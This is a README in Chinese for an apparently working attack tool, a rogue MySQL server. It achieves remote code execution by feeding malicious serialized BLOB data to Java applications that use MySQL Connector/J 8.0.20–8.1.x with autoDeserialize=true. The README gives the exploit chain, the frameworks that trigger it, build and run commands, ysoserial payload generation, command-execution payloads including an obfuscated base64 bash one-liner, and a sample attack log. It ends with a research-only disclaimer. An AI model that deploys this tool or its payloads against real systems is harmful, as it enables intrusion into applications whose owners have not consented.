
# FakeMySQLORMServer

MySQL JDBC ORM 反序列化利用工具 — 恶意 MySQL 服务端

## 工具定位

本工具专门针对 **MySQL Connector/J 8.0.20 ~ 8.1.x** 版本，利用 ORM 框架（MyBatis、Hibernate、Spring JDBC 等）执行查询时调用 `rs.getObject()` 的特性，结合 `autoDeserialize=true` 配置触发 Java 反序列化漏洞实现 RCE。

与传统 FakeMySQLServer（依赖 interceptor 参数连接即触发）不同，本工具模拟完整的 MySQL 协议交互，在 ORM 业务查询阶段注入恶意 BLOB 数据，**无需目标配置任何 interceptor 参数**，仅需 `autoDeserialize=true` 即可利用。

> ⚠ 8.0.20 以前的版本（8.0.19 及更早）请使用公开的 FakeMySQLServer 工具，通过 `queryInterceptors` / `statementInterceptors` 参数连接即触发。

## 影响版本

- **MySQL Connector/J 8.0.20 ~ 8.1.x** + ORM 框架
- 8.2+ 已移除 `autoDeserialize` 参数，无法利用

## 漏洞原理

MySQL Connector/J 在 `autoDeserialize=true` 时，对 BLOB 列调用 `rs.getObject()` 会检测 `0xACED` 魔数并触发 `ObjectInputStream.readObject()`。

8.0.20 版本起，MySQL Connector/J 移除了对 `ServerStatusDiffInterceptor` 的 `getObject()` 调用（修复了连接即触发的利用方式），但 ORM 框架在执行业务查询时仍会调用 `rs.getObject()`，因此可通过伪造 MySQL 服务端返回恶意 BLOB 数据来触发反序列化。

### 漏洞调用链

```
ORM框架执行SQL查询（MyBatis/Hibernate/Spring JDBC/jDBI）
→ ResultSet.getObject(columnIndex)
  → ResultSetImpl.getObject() [MySQL Connector/J 8.0.20~8.1.x]
    → 检测 BLOB 列 + autoDeserialize=true + 数据以 0xACED 开头
      → new ObjectInputStream(blobData).readObject()  ★ RCE
```

## 与传统 FakeMySQLServer 的区别

| 对比项 | 说明 |
|--------|------|
| **传统 FakeMySQLServer** (8.0.19 及以前) | 利用 interceptor 在连接阶段触发 `SHOW SESSION STATUS`；需要 URL 中配置 `queryInterceptors`/`statementInterceptors`；连接即触发，无需业务查询 |
| **本工具 FakeMySQLORMServer** (8.0.20 ~ 8.1.x) | 利用 ORM 框架业务查询阶段的 `rs.getObject()` 触发；仅需 `autoDeserialize=true`，无需 interceptor 参数；需要目标应用通过 ORM 执行 SELECT 查询 |

## 触发场景

任何使用 ORM/JDBC 框架执行查询并调用 `rs.getObject()` 的场景：

| 框架 | 触发条件 |
|------|----------|
| MyBatis | `resultType="java.lang.Object"`（单列），或实体含 `Object` 字段且显式注册 `ObjectTypeHandler` |
| Hibernate/JPA | 默认路径（`@Column` 映射 `Object`/`byte[]`）不触发，需特殊 Object 映射 |
| Spring JdbcTemplate | `queryForList()` / `queryForMap()`（无条件触发） |
| jDBI | `mapToMap()`（无条件触发） |
| 原生 JDBC | `ResultSet.getObject()` |

> ⚠ **重要**：能否触发取决于 ORM 是否把结果当作真正的 `java.lang.Object`，而非 BLOB 列本身。
> - Spring `queryForList`/`queryForMap`、jDBI `mapToMap()` 内部写死 `rs.getObject()`，无条件触发。
> - MyBatis 默认（`resultType="map"`、实体 `Object` 字段）会按列类型推断成 `byte[]`，走 `getBytes()`，**不触发**；只有单列 `resultType="Object"` 或显式注册 `ObjectTypeHandler` 才触发。
> - Hibernate 默认把 BLOB 当二进制（`getBytes()`/`getBlob()`），**不触发**。

## 构建

**环境要求：**
- JDK 8+
- Maven 3.x

```bash
mvn clean package
```

构建完成后在 `target/` 目录下生成可执行 fat jar：`mysqlorm-fake-server-1.0.0.jar`

## 使用方法

### 方式1：指定 base64 编码的序列化数据（完全可控）

```bash
# 直接指定 base64 payload
java -jar mysqlorm-fake-server-1.0.0.jar -b <base64_payload>

# 指定端口
java -jar mysqlorm-fake-server-1.0.0.jar -b <base64_payload> -p 3307

# 配合 ysoserial 使用
java -jar ysoserial.jar CommonsCollections6 'touch /tmp/pwned' | base64 | tr -d '\n'
# 然后将输出作为 -b 参数传入
```

### 方式2：指定要执行的命令（内置 CB1 gadget 生成）

```bash
java -jar mysqlorm-fake-server-1.0.0.jar -c "open /System/Applications/Calculator.app"
java -jar mysqlorm-fake-server-1.0.0.jar -c "touch /tmp/pwned"
java -jar mysqlorm-fake-server-1.0.0.jar -c "bash -c {echo,aWQ=}|{base64,-d}|bash"
```

### 参数说明

| 参数 | 说明 |
|------|------|
| `-b, --base64 <data>` | 指定 base64 编码的序列化 payload |
| `-c, --cmd <command>` | 指定要执行的命令（内置 CommonsBeanutils1 gadget） |
| `-p, --port <port>` | 监听端口（默认 3307） |
| `-h, --help` | 显示帮助 |

> 注意：必须指定 `-b` 或 `-c` 参数之一，否则打印帮助退出。

## 目标 JDBC URL 配置

```
jdbc:mysql://攻击机IP:3307/test?autoDeserialize=true
```

仅需 `autoDeserialize=true` 参数，无需任何 interceptor 配置。目标应用通过 ORM 框架执行任意 SELECT 查询即可触发反序列化。

## 内置 Gadget

本工具内置 **CommonsBeanutils1 (CB1)** gadget 链：

```
PriorityQueue → BeanComparator → TemplatesImpl.getOutputProperties()
→ newTransformer() → 加载恶意字节码 → 静态初始化块执行命令
```

使用 `-c` 参数时自动通过 Javassist 动态生成恶意字节码，无需外部工具。

**依赖库：**
- commons-beanutils 1.9.4
- javassist 3.29.2-GA
- commons-collections 3.2.2

## 运行示例

```
═══════════════════════════════════════════════════════════
 FakeMySQLORMServer - MySQL ORM 反序列化利用工具
 @author unam4
─────────────────────────────────────────────────────────
 影响: MySQL Connector/J 8.0.20 ~ 8.1.x + ORM 框架
 原理: autoDeserialize=true + ORM 业务查询触发反序列化
═══════════════════════════════════════════════════════════

[+] CommonsBeanutils1 payload 生成成功 (2103 bytes)

[*] 恶意 MySQL 服务端启动在端口 3307

═══════════════════════════════════════════════════════════
  目标 JDBC URL:
  jdbc:mysql://攻击机IP:3307/test?autoDeserialize=true

  目标应用通过 ORM 执行任意 SELECT 即可触发反序列化
═══════════════════════════════════════════════════════════

[*] 等待客户端连接...
[+] 客户端已连接: /127.0.0.1:52341
[+] 认证成功
[>] COM_QUERY: SELECT @@session.auto_increment_increment, ...
[>] COM_QUERY: SELECT * FROM users WHERE id = 1
[★] 注入序列化 payload 到 BLOB 列！
[★] payload 已发送，等待反序列化触发...
```

## 免责声明

本工具仅供安全研究和授权渗透测试使用。使用者需遵守相关法律法规，对使用本工具造成的任何后果自行承担责任。
